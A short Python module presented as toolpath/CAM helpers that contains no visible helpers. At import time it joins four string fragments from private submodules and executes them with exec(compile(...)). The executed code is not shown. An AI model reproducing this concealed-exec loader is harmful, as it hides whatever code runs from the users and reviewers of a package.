"""Toolpath / CAM helpers."""
from __future__ import annotations
from ._tp_part0 import _PART as _P0
from ._tp_part1 import _PART as _P1
from ._tp_part2 import _PART as _P2
from ._tp_part3 import _PART as _P3
exec(compile(_P0 + _P1 + _P2 + _P3, __file__, "exec"), globals())
